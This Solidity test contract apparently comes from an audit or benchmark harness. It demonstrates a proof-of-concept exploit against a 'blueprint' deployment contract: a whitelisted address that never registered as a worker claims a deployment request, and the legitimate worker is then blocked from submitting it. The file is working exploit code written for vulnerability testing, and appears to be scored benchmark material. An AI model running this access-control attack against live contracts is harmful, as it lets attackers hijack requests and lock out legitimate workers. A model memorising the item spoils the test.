// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L11_r1 is ExhibitHarness {
    address constant USER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Legitimate worker registers a public key.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        // Whitelist a privileged non-worker attacker.
        address[] memory wl = new address[](1);
        wl[0] = ATTACKER;
        blueprint.setWhitelistAddresses(wl);

        _attacker(ATTACKER);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqA = _createRequest(pidA);
        bytes32 reqB = _createRequest(pidB);

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(workerAddress);
        bool okBefore = _probe("workerSubmitDeployment", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate worker could not submit before attack");

        // Attacker is whitelisted but has never registered as a worker.
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker unexpectedly registered");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(workerAddress);
        bool okAfter = _probe("workerSubmitDeployment", address(blueprint), dataB);
        assertFalse(okAfter, "legitimate worker still able to submit after attacker pickup");
    }
}
